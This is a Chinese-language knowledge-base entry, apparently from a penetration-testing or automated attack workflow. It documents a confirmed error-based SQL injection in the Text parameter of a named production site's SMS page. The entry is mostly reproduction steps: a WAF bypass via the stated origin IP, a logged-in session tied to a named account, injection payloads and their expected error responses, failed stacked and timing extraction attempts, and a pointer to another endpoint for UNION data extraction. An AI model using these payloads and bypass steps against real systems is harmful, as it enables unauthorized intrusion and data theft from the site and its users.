# wdsd /SystemSMSSend_ShangHu.aspx —— Text 参数报错型 SQL 注入（OleDb 字符串拼接；注入成立、当前不可取数）

## 定性
- 入口：员工/管理员登录后的 postback `__EVENTTARGET=Button1`，查询关键字参数 `Text` 被字符串拼接进 OleDb(SQL Server) 语句。
- 源码定位（异常栈直出物理路径+行号）：`accrm.SystemSMSSend_ShangHu.SetData()`，`h:\188071(wdsd)\SystemSMSSend_ShangHu.aspx.cs:行号 135`。
- 注入证据链：合法值固定错误 → 加单引号变语法错误 → `')--` 闭合回基线，稳定真假分叉。
- 硬限制：该页基础查询引用了库中不存在的列 `dianhua`（编译期即失败），UNION / 堆叠（waitfor、select 1/0）/ convert 报错全部不执行 —— **注入点成立但本端点取不了数**。同平台另一端点 MyShangHuAdd.aspx?id 已有完整 UNION 取数条目（kb code: fenrunbao-wdsd-myshanghuadd-id-error-based-sqli），要取数走那边。

## 前置条件
1. 登录态：员工/管理员会话 Cookie `.ASPXAUTH`（finding#100 实测账号 abao15960 / <REDACTED>，Role=10）。
2. 直连源站绕阿里云 WAF：`--resolve wdsd.fenrunbao.cn:443:47.99.166.9`（curl）或 requests 关代理直连（trust_env=False / --noproxy '*'）。

## 复现步骤与判据（顺序执行）

### 0. GET 页面 = 固定 500（页面自身 bug，不是拦截，别浪费 time）
```
GET /SystemSMSSend_ShangHu.aspx
Host: wdsd.fenrunbao.cn
Cookie: .ASPXAUTH=<登录态>
```
→ HTTP 500，PageErr：OleDbException (0x80040E37)「对象名 'as_Money' 无效」（栈：InitializeData 行53 / Page_Load 行40）。
原因：页面初始化 SQL 引用了不存在的表，正常 GET 拿不到表单。

### 1. postback 绕过 Page_Load 的 InitializeData，拿真实表单
```
POST /SystemSMSSend_ShangHu.aspx
__EVENTTARGET=ControlButton1$ButtonSend
```
→ HTTP 200，约 14957B，title=SystemSMSSend，表单字段：Text / List_NoteType / type / List_SendName / List_SendTo / Text_NoteBody。

### 2. 基线（合法值 → 固定错误文案）
```
POST /SystemSMSSend_ShangHu.aspx
__EVENTTARGET=Button1&Text=abc
```
→ HTTP 200，约 1821B，PageErr OleDbException (0x80040E14)「列名 'dianhua' 无效」，栈定位 `SystemSMSSend_ShangHu.SetData()` …aspx.cs:行号 135。记住该文案与字节数，后面全靠它分叉。

### 3. 注入判定：加单引号改变语法
```
__EVENTTARGET=Button1&Text=abc'
```
→ HTTP 200，约 1856B，「字符串 ') ' 后的引号不完整。 '%' 附近有语法错误。」⇒ Text 被字符串拼接进 SQL。
（对照：Text=abc'-- → 约 1750B「'%abc' 附近有语法错误」，同向。）

### 4. 闭合对照：排除偶发/统一拦截
```
__EVENTTARGET=Button1&Text=abc')--
```
→ HTTP 200，约 1821B，回到基线「列名 'dianhua' 无效」⇒ 语法被 `')--` 吸收回原语句，真假分叉稳定，注入成立。

### 5. 取数尝试（实测全部失败，勿复走）
- `Text=abc');waitfor delay '0:0:3'--` → 0.58s 返回同一 dianhua 错误（无 3s 延时）⇒ 堆叠语句不执行。
- `Text=abc');select 1/0--` → 同一错误。
- `Text=abc') and 1=convert(int,db_name())--` → 同一错误。
原因：同一批次内基础 SELECT 编译期失败（列 dianhua 不存在）→ 整批中止，后续语句/表达式没机会执行；UNION 取数同理。

## 判据汇总
- 成立：加引号 → 错误文案从基线变为引号/语法错误；`')--` 闭合 → 稳定回基线。
- 证伪：加引号与合法值返回完全一致（无文案变化），或 `')--` 闭合后仍报语法错。

## 失败时常见原因
1. 未直连源站（被阿里云 WAF 接管）：确认解析指向 47.99.166.9，响应里应有真实 PageErr OleDbException 栈，而不是 WAF 拦截页。
2. `.ASPXAUTH` 缺失/过期：postback 被踢回登录页，拿不到表单。
3. 直接 GET：固定 500（as_Money 表缺失），必须用 `__EVENTTARGET` postback 进入 SetData()。
4. `__EVENTTARGET` 用错：查询按钮是 `Button1`；`ControlButton1$ButtonSend` 那一步只是用来取表单字段。

## 证据与出处
task#14 finding#100（findings.status=confirmed，finding_checks.verdict=verified）；2026-11-04 (+08) 本机 Python3 requests 直连 47.99.166.9:443；响应落盘任务工作区 data/tasks/14/i2982/sms_sqli_*.html。